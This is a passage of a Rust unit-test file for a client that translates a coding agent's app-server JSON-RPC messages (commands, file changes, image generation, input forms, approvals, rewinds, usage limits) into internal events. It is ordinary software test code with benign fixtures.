            "bash -lc \"grep -rn 'fn main' src\"",
            "grep -rn 'fn main' src",
        ),
        ("python3 -c 'print(1)'", "python3 -c 'print(1)'"),
        ("/bin/zsh -lc 'ls' extra", "/bin/zsh -lc 'ls' extra"),
        ("zsh -lc 'unterminated", "zsh -lc 'unterminated"),
    ] {
        let item = map_item(&json!({"type":"commandExecution","id":"cmd","command":reported,"aggregatedOutput":"","status":"inProgress"})).unwrap();
        assert_ev!(item.content, ItemContent::CommandExecution { command, .. } if command == shown);
    }
}

#[test]
fn maps_core_item_kinds_reasoning_and_user_text() {
    assert_ev!(map_item(&j(r#"{"type":"commandExecution","id":"cmd-1","command":"pwd","aggregatedOutput":"/tmp\n","exitCode":0,"status":"completed"}"#)).unwrap().content, ItemContent::CommandExecution { exit_code: Some(0), status: ItemStatus::Completed, .. });
    assert_ev!(&map_item(&j(r#"{"type":"fileChange","id":"patch-1","status":"completed","changes":[{"path":"hello.txt","kind":{"type":"add"},"diff":"+hi"}]}"#)).unwrap().content, ItemContent::FileChange { changes, .. } if changes[0].kind == FileChangeKind::Create);
    assert_ev!(map_item(&j(r#"{"type":"imageView","id":"image-1","path":"/tmp/screenshot.png"}"#)).unwrap().content, ItemContent::ImageRead { path, .. } if path == "/tmp/screenshot.png");
    assert_ev!(map_item(&j(r#"{"type":"hookPrompt","id":"hook-1"}"#)).unwrap().content, ItemContent::Other { provider_kind, .. } if provider_kind == "hookPrompt");
    assert_ev!(map_item(&j(r#"{"type":"reasoning","id":"r1","summary":["summary"],"content":["detail"]}"#)).unwrap().content, ItemContent::Reasoning { text } if text == "summary\ndetail");
    assert!(map_item(&j(r#"{"type":"userMessage","id":"u1","content":[{"type":"text","text":"hello"},{"type":"image","url":"x"}]}"#)).is_none());
}

#[test]
fn sleeps_and_image_generations_arrive_as_their_calls() {
    let sleep = j(r#"{"type":"sleep","id":"call_000000000000000000000003","durationMs":20000}"#);
    let call = |status| ItemContent::ToolCall {
        image_reads: Vec::new(),
        name: "sleep".into(),
        input: j(r#"{"duration_ms":20000}"#),
        output: None,
        status,
        family: Some(Box::new(ToolFamily::Wait {
            duration_ms: 20_000,
        })),
        workflow: None,
    };
    assert_eq!(
        (
            lifecycle_item("item/started", &sleep).unwrap().content,
            lifecycle_item("item/completed", &sleep).unwrap().content
        ),
        (call(ItemStatus::InProgress), call(ItemStatus::Completed))
    );

    let picture = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==";
    let saved = "/home/user/.codex/generated_images/00000000-0000-7000-8000-000000000066/exec-00000000-0000-4000-8000-000000000067.png";
    let generation = json!({"type":"imageGeneration","id":"exec-00000000-0000-4000-8000-000000000067","status":"completed","revisedPrompt":"Edit the reference image: keep the subject, make the background transparent.","result":picture,"transparentBackground":true,"failure":null,"savedPath":saved,"inputImages":[{"path":"/home/user/project/assets/reference.png","sha256":"0000000000000000000000000000000000000000000000000000000000000001"}],"generationId":"00000000-0000-4000-8000-000000000068","startedAtMs":1_793_534_383_829_u64,"completedAtMs":1_793_534_414_873_u64});
    assert_eq!(
        lifecycle_item("item/completed", &generation)
            .unwrap()
            .content,
        ItemContent::ToolCall {
            image_reads: vec![Attachment {
                media_type: "image/png".into(),
                data_base64: picture.into(),
                source_path: Some(saved.into())
            }],
            name: "image_generation".into(),
            input: j(
                r#"{"revised_prompt":"Edit the reference image: keep the subject, make the background transparent.","input_images":["/home/user/project/assets/reference.png"]}"#
            ),
            output: None,
            status: ItemStatus::Completed,
            family: Some(Box::new(ToolFamily::ImageGeneration {
                prompt: Some(
                    "Edit the reference image: keep the subject, make the background transparent."
                        .into()
                )
            })),
            workflow: None,
        }
    );
}

#[test]
fn file_change_contents_become_unified_patches() {
    let item = map_item(&j(r#"{"type":"fileChange","id":"patch-content","status":"completed","changes":[{"path":"new.md","kind":{"type":"add"},"diff":"hello\n- list\n++literal\n\nlast"},{"path":"old.md","kind":{"type":"delete"},"diff":"hello\n"},{"path":"empty","kind":{"type":"add"},"diff":""},{"path":"edit","kind":{"type":"update","move_path":null},"diff":"@@ -1 +1 @@\n-old\n+new\n"}]}"#)).unwrap();
    let changes = extract_ev!(item.content, ItemContent::FileChange { changes, .. } => changes);
    assert_eq!(
        changes
            .iter()
            .map(|c| c.diff.as_deref())
            .collect::<Vec<_>>(),
        [
            Some(
                "@@ -0,0 +1,5 @@\n+hello\n+- list\n+++literal\n+\n+last\n\\ No newline at end of file\n"
            ),
            Some("@@ -1,1 +0,0 @@\n-hello\n"),
            Some(""),
            Some("@@ -1 +1 @@\n-old\n+new\n")
        ]
    );
}

#[test]
fn request_user_input_maps_questions_and_answer_wire_shape() {
    with_actor(async |mut actor, events| {
        actor.line_s(r#"{"id":55,"method":"item/tool/requestUserInput","params":{"threadId":"thread-1","turnId":"turn-1","itemId":"item-1","isBlocking":true,"autoResolutionMs":null,"questions":[{"id":"os","header":"Target","question":"macOS or Linux?","options":[{"label":"macOS","description":"apple"}],"isOther":true,"isSecret":false},{"id":"free","header":"","question":"Any notes?","isOther":false,"isSecret":false,"options":null}]}}"#).await;
        let (request_id, questions) = extract_ev!(events.try_recv().unwrap(), AgentEvent::UserInputRequested { request_id, questions, .. } => (request_id, questions));
        assert_eq!(
            (
                request_id.as_str(),
                questions.len(),
                questions[0].id.as_str(),
                questions[0].options[0].label.as_str(),
                questions[0].multi_select,
                questions[1].id.as_str(),
                questions[1].header.as_str(),
                questions[1].question.as_str(),
                questions[1].options.is_empty()
            ),
            (
                "55",
                2,
                "os",
                "macOS",
                false,
                "free",
                "",
                "Any notes?",
                true
            )
        );
        actor
            .respond_input("55", j(r#"{"os":"macOS","free":["a","b"]}"#))
            .await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::UserInputResolved { request_id, .. } if request_id == "55");
        let resp = sent(&mut actor).await;
        assert_eq!(
            (
                &resp["id"],
                &resp["result"]["answers"]["os"]["answers"],
                &resp["result"]["answers"]["free"]["answers"]
            ),
            (&json!(55), &json!(["macOS"]), &json!(["a", "b"]))
        );
    });
}

#[test]
fn elicitation_form_maps_fields_and_accepts_typed_content() {
    with_actor(async |mut actor, events| {
        actor.line_s(r#"{"id":81,"method":"mcpServer/elicitation/request","params":{"serverName":"calendar","threadId":"thread-1","mode":"form","message":"Fill this in","requestedSchema":{"type":"object","properties":{"name":{"type":"string","title":"Name"},"age":{"type":"integer","description":"Your age?"},"active":{"type":"boolean"},"choice":{"type":"string","oneOf":[{"const":"wire-a","title":"Choice A"},{"const":"wire-b","title":"Choice B"}]},"tags":{"type":"array","items":{"anyOf":[{"const":"red-wire","title":"Red"},{"const":"blue-wire","title":"Blue"}]}},"named":{"type":"string","enum":["wire-1","wire-2"],"enumNames":["First","Second"]},"bare":{"type":"string","enum":["x","y"]}}}}}"#).await;
        let (request_id, questions) = extract_ev!(events.try_recv().unwrap(), AgentEvent::UserInputRequested { request_id, questions, .. } => (request_id, questions));
        assert_eq!(
            (
                request_id.as_str(),
                questions.iter().map(|q| q.id.as_str()).collect::<Vec<_>>()
            ),
            (
                "81",
                vec!["name", "age", "active", "choice", "tags", "named", "bare"]
            )
        );
        let expected: [(&str, Option<&str>, &[&str], bool); 7] = [
            ("calendar: Name", Some("Fill this in"), &[], false),
            ("calendar: age", Some("Your age?"), &[], false),
            (
                "calendar: active",
                Some("Fill this in"),
                &["Yes", "No"],
                false,
            ),
            (
                "calendar: choice",
                Some("Fill this in"),
                &["Choice A", "Choice B"],
                false,
            ),
            (
                "calendar: tags",
                Some("Fill this in"),
                &["Red", "Blue"],
                true,
            ),
            ("calendar: named", None, &["First", "Second"], false),
            ("calendar: bare", None, &["x", "y"], false),
        ];
        for (q, (header, prompt, labels, multi)) in questions.iter().zip(expected) {
            assert_eq!(
                (
                    q.header.as_str(),
                    q.multi_select,
                    q.options
                        .iter()
                        .map(|o| o.label.as_str())
                        .collect::<Vec<_>>()
                        .as_slice()
                ),
                (header, multi, labels)
            );
            if let Some(p) = prompt {
                assert_eq!(q.question, p);
            }
        }
        actor.respond_input("81", j(r#"{"name":"Ada","age":"42","active":"Yes","choice":"Choice B","tags":["Red","Blue"],"named":"Second","bare":"y"}"#)).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::UserInputResolved { request_id, .. } if request_id == "81");
        let resp = sent(&mut actor).await;
        assert_eq!(
            (resp.get("error"), &resp),
            (
                None,
                &j(
                    r#"{"id":81,"result":{"action":"accept","content":{"active":true,"age":42,"choice":"wire-b","name":"Ada","tags":["red-wire","blue-wire"],"named":"wire-2","bare":"y"}}}"#
                )
            )
        );
    });
}

#[test]
fn elicitation_answer_that_does_not_fit_goes_back_to_the_user() {
    with_actor(async |mut actor, events| {
        actor.line_s(r#"{"id":82,"method":"mcpServer/elicitation/request","params":{"threadId":"thread-1","turnId":"turn-1","serverName":"numbers","mode":"form","_meta":null,"message":"How many?","requestedSchema":{"type":"object","properties":{"count":{"type":"integer","title":"Count"},"note":{"type":"string","title":"Note"}},"required":["count"]}}}"#).await;
        let _ = events.try_recv().unwrap();
        let respond = async |actor: &mut TestActor, count: &str| {
            actor
                .respond_input("82", json!({"count": count, "note": "weekly"}))
                .await;
        };
        respond(&mut actor, "1,000").await;
        assert!(written(&mut actor).await.is_empty());
        assert_ev!(events.try_recv().unwrap(), AgentEvent::Warning { message } if message.contains("numbers: Count"));
        let (request_id, questions) = extract_ev!(events.try_recv().unwrap(), AgentEvent::UserInputRequested { request_id, questions, .. } => (request_id, questions));
        assert_eq!(
            (
                request_id.as_str(),
                questions
                    .iter()
                    .map(|q| q.prefill.as_deref())
                    .collect::<Vec<_>>()
            ),
            ("82", vec![Some("1,000"), Some("weekly")])
        );
        assert!(events.try_recv().is_err());

        respond(&mut actor, "1000").await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::UserInputResolved { request_id, .. } if request_id == "82");
        assert_eq!(
            sent(&mut actor).await,
            j(r#"{"id":82,"result":{"action":"accept","content":{"count":1000,"note":"weekly"}}}"#)
        );
    });
}

#[test]
fn elicitation_url_cancels_or_accepts_without_content() {
    with_actor(async |mut actor, events| {
        for (id, answer, action) in [
            (83, "Cancel", "cancel"),
            (84, "I've opened the link", "accept"),
        ] {
            actor.line(json!({"id":id,"method":"mcpServer/elicitation/request","params":{"serverName":"oauth","threadId":"thread-1","mode":"url","elicitationId":format!("elicit-{id}"),"message":"Authorize access","url":"https://example.test/authorize"}})).await;
            let questions = extract_ev!(events.try_recv().unwrap(), AgentEvent::UserInputRequested { questions, .. } => questions);
            assert!(
                questions[0]
                    .question
                    .contains("https://example.test/authorize")
                    && questions[0].id == "url"
            );
            actor
                .respond_input(&id.to_string(), json!({"url": answer}))
                .await;
            let _ = events.try_recv().unwrap();
            let resp = sent(&mut actor).await;
            assert_eq!(
                (
                    resp["result"]["action"].as_str(),
                    resp["result"].get("content")
                ),
                (Some(action), None)
            );
        }
    });
}

#[test]
fn notices_outside_a_turn_reach_the_user_as_codex_gave_them() {
    with_actor(async |mut actor, events| {
        let ignored = "Codex is ignoring 1 unrecognized configuration setting.\n  user (/home/user/.codex/config.toml): `quux` is ignored.";
        for line in [
            json!({"method":"configWarning","params":{"summary":ignored,"details":null}}),
            json!({"method":"warning","params":{"threadId":"thread-1","message":ignored}}),
            j(
                r#"{"method":"configWarning","params":{"summary":"Invalid configuration; using defaults.","details":"/home/user/.codex/config.toml:3:7: invalid type: integer `5`, expected a string","path":"/home/user/.codex/config.toml","range":{"start":{"line":3,"column":7},"end":{"line":3,"column":7}}}}"#,
            ),
            j(
                r#"{"method":"deprecationNotice","params":{"summary":"`[features].frob` is deprecated and ignored.","details":"Remove `frob` from [features] in config.toml."}}"#,
            ),
            j(
                r#"{"method":"mcpServer/startupStatus/updated","params":{"name":"tracker","status":"failed","threadId":"thread-1","error":"MCP client for `tracker` failed to start: handshake refused","failureReason":null}}"#,
            ),
        ] {
            actor.line(line).await;
        }
        let shown: Vec<_> = std::iter::from_fn(|| events.try_recv().ok())
            .map(|e| extract_ev!(e, AgentEvent::Warning { message } => message))
            .collect();
        assert_eq!(
            shown,
            [
                ignored,
                "Invalid configuration; using defaults.\n/home/user/.codex/config.toml:3:7: invalid type: integer `5`, expected a string",
                "`[features].frob` is deprecated and ignored.\nRemove `frob` from [features] in config.toml.",
                "MCP client for `tracker` failed to start: handshake refused",
            ]
        );
    });
}

#[test]
fn maps_fixture_approval_response() {
    with_actor(async |mut actor, events| {
        let approval_line = include_str!("../../tests/fixtures/codex/v2_messages.jsonl")
            .lines()
            .find(|l| {
                serde_json::from_str::<Value>(l)
                    .is_ok_and(|v| v["method"] == "item/fileChange/requestApproval")
            })
            .unwrap();
        for (decision, wire) in [
            (
                ApprovalDecision::Option("acceptForSession".into()),
                "acceptForSession",
            ),
            (ApprovalDecision::Cancel, "cancel"),
        ] {
            actor.line_s(approval_line).await;
            assert_ev!(events.try_recv().unwrap(), AgentEvent::ApprovalRequested(ApprovalRequest { id, .. }) if id == "41");
            actor.respond_approval("41", decision.clone()).await;
            assert_ev!(events.try_recv().unwrap(), AgentEvent::ApprovalResolved { request_id, decision: r } if request_id == "41" && *r == decision);
            assert_eq!(
                sent(&mut actor).await,
                json!({"id":41, "result":{"decision":wire}})
            );
        }
    });
}

#[test]
fn a_rewind_reverts_the_thread_before_a_finished_turn() {
    with_actor(async |mut actor, events| {
        let next = || events.try_recv().unwrap();
        actor.turn_started("T1").await;
        actor.turn_completed("T1").await;
        assert_ev!(next(), AgentEvent::TurnStarted { .. });
        assert_ev!(next(), AgentEvent::TurnCompleted { .. });
        assert_eq!(
            serde_json::to_value(next()).unwrap(),
            j(r#"{"type":"turn_checkpoint","turn_id":"T1","checkpoint_id":"T1"}"#)
        );

        actor.turn_started("T2").await;
        assert_ev!(next(), AgentEvent::TurnStarted { .. });
        async fn revert(actor: &mut TestActor) -> Value {
            actor
                .cmd(SessionCommand::Rewind {
                    checkpoint_id: "T1".into(),
                    mode: RewindMode::Conversation,
                    last_message: None,
                })
                .await;
            let req = sent(actor).await;
            assert_eq!(
                (&req["method"], &req["params"]),
                (
                    &json!("thread/revert"),
                    &j(r#"{"threadId":"thread-1","beforeTurnId":"T1"}"#)
                )
            );
            req["id"].clone()
        }
        let id = revert(&mut actor).await;
        actor.line(json!({"id": id, "result": {"thread":{"id":"thread-1","historyMode":"paginated","ephemeral":false,"turns":[]},"turnsBackwardsCursor":null,"itemsBackwardsCursor":null}})).await;
        assert_eq!(
            serde_json::to_value(next()).unwrap(),
            j(r#"{"type":"turn_completed","turn_id":"T2","status":"interrupted","usage":null}"#)
        );
        assert_eq!(
            serde_json::to_value(next()).unwrap(),
            j(
                r#"{"type":"rewind_completed","checkpoint_id":"T1","mode":"conversation","prefill":null,"later_history":"truncated"}"#
            )
        );

        let id = revert(&mut actor).await;
        actor.line(json!({"id": id, "error": {"code": -32600, "message": "ephemeral threads do not support thread/revert"}})).await;
        assert_ev!(next(), AgentEvent::RewindFailed { failure, .. } if failure.reason == RewindFailureReason::Unsupported && failure.detail.as_deref().is_some_and(|d| d.contains("ephemeral")));
        assert!(events.try_recv().is_err());
    });
}

async fn replies(replies: impl IntoIterator<Item = (i64, Value)>) -> Receiver<ChildOutput> {
    let (tx, rx) = smol::channel::unbounded();
    for (id, result) in replies {
        tx.send(ChildOutput::Line(
            json!({"id": id, "result": result}).to_string(),
        ))
        .await
        .unwrap();
    }
    rx
}

async fn open_thread_fixture(
    actor: &mut Actor,
    model_name: &str,
    configured: Option<&str>,
    history_mode: &str,
    ephemeral: bool,
    models: Vec<Value>,
) -> OpenedThread {
    let thread = json!({"id":"thread-1","sessionId":"session-1","forkedFromId":null,"parentThreadId":null,"preview":"","ephemeral":ephemeral,"historyMode":history_mode,"modelProvider":"openai","model":model_name,"reasoningEffort":configured,"createdAt":1767225600,"updatedAt":1767225600,"status":{"type":"idle"},"path":null,"cwd":"/home/user/project","cliVersion":"0.167.0","source":"appServer","projectId":null,"turns":[]});
    let replies = replies([
        (1, j(r#"{"userAgent":"codex_cli_rs/0.167.0","codexHome":"/home/user/.codex","platformFamily":"unix","platformOs":"linux"}"#)),
        (2, json!({"thread":thread,"model":model_name,"modelProvider":"openai","serviceTier":null,"cwd":"/home/user/project","approvalPolicy":"on-request","approvalsReviewer":"user","sandbox":{"type":"workspaceWrite","writableRoots":[],"networkAccess":false,"excludeTmpdirEnvVar":false,"excludeSlashTmp":false},"activePermissionProfile":null,"reasoningEffort":configured})),
        (3, j(r#"{"data":[],"nextCursor":null}"#)),
        (4, j(r#"{"data":[]}"#)),
        (5, json!({"data":models,"nextCursor":null})),
    ]).await;
    let options = SessionOptions::for_query(
        PathBuf::from("/home/user/project"),
        None,
        LaunchEnv::default(),
        Default::default(),
    );
    initialize_and_open_thread(&options, &mut actor.stdin, &replies)
        .await
        .unwrap()
}

#[test]
fn a_turn_runs_at_the_chosen_then_configured_then_the_models_effort() {
    smol::block_on(async {
        let efforts: Vec<Value> = ["low", "medium", "high"]
            .map(|e| json!({"reasoningEffort":e,"description":""}))
            .into();
        let model = |slug: &str, default: &str, is_default: bool| json!({"id":slug,"model":slug,"upgrade":null,"upgradeInfo":null,"availabilityNux":null,"displayName":slug,"description":"","modelSpecialty":null,"hidden":false,"supportedReasoningEfforts":efforts,"defaultReasoningEffort":default,"inputModalities":["text"],"supportsPersonality":false,"multiAgentVersion":null,"additionalSpeedTiers":[],"serviceTiers":[],"defaultServiceTier":null,"availableAccessPrograms":null,"isDefault":is_default});
        for (configured, chosen, effort) in [
            (None, None, "low"),
            (Some("high"), None, "high"),
            (Some("high"), Some("medium"), "medium"),
        ] {
            let (mut actor, _) = test_actor();
            let opened = open_thread_fixture(
                &mut actor,
                "gpt-6-sol",
                configured,
                "paginated",
                false,
                vec![
                    model("gpt-6-luna", "medium", false),
                    model("gpt-6-sol", "low", true),
                ],
            )
            .await;
            assert!(opened.warnings.is_empty());
            assert_eq!(
                written(&mut actor).await.last().unwrap(),
                &j(r#"{"id":5,"method":"model/list","params":{"includeHidden":true}}"#)
            );
            (
                actor.model,
                actor.default_model,
                actor.config_effort,
                actor.model_efforts,
            ) = (
                opened.model,
                opened.default_model,
                opened.config_effort,
                opened.model_efforts,
            );
            if let Some(c) = chosen {
                actor
                    .cmd(SessionCommand::SetOption {
                        id: "reasoningEffort".into(),
                        value: json!(c),
                    })
                    .await;
            }
            assert_eq!(
                actor.build_turn_params("go on", None, &[])["collaborationMode"]["settings"],
                json!({"model":"gpt-6-sol","reasoning_effort":effort,"developer_instructions":null})
            );
        }
    });
}

#[test]
fn a_thread_says_whether_it_can_be_reverted() {
    smol::block_on(async {
        for (history_mode, ephemeral, unrevertable) in [
            ("paginated", false, None),
            ("legacy", false, Some(RewindFailureReason::Unsupported)),
            ("paginated", true, Some(RewindFailureReason::Unsupported)),
        ] {
            let (mut actor, _) = test_actor();
            let opened = open_thread_fixture(
                &mut actor,
                "gpt-5.5",
                None,
                history_mode,
                ephemeral,
                Vec::new(),
            )
            .await;
            assert_eq!(opened.unrevertable, unrevertable);
            assert!(opened.warnings.is_empty());
        }
    });
}

#[test]
fn a_turn_stopped_by_the_usage_limit_names_the_last_full_window_to_reset() {
    with_actor(async |mut actor, events| {
        for (limits, error, expected) in [
            (
                r#"{"limitId":"codex","primary":{"usedPercent":40,"resetsAt":100},"secondary":{"usedPercent":100,"resetsAt":900}}"#,
                "usageLimitExceeded",
                Some(900),
            ),
            (
                r#"{"limitId":"codex","primary":{"usedPercent":100,"resetsAt":200},"secondary":null}"#,
                "usageLimitExceeded",
                Some(900),
            ),
            (
                r#"{"limitId":"other","primary":{"usedPercent":100,"resetsAt":300},"secondary":null}"#,
                "usageLimitExceeded",
                Some(300),
            ),
            (
                r#"{"limitId":"other","primary":{"usedPercent":100,"resetsAt":300},"secondary":null}"#,
                "badRequest",
                None,
            ),
            (
                r#"{"limitId":"other","primary":{"usedPercent":60,"resetsAt":300},"secondary":null}"#,
                "usageLimitExceeded",
                None,
            ),
        ] {
            actor
                .notify(
                    "account/rateLimits/updated",
                    json!({"rateLimits": j(limits)}),
                )
                .await;
            actor.turn_started("turn").await;
            actor.notify("turn/completed", json!({"threadId":"thread-1","turn":{"id":"turn","status":"failed","error":{"message":"stopped","codexErrorInfo":error}}})).await;
            let reset =
                std::iter::from_fn(|| events.try_recv().ok()).find_map(|event| match event {
                    AgentEvent::UsageLimitReached { resets_at } => Some(resets_at),
                    _ => None,
                });
            assert_eq!(reset, expected, "{error} with {limits}");
        }
    });
}
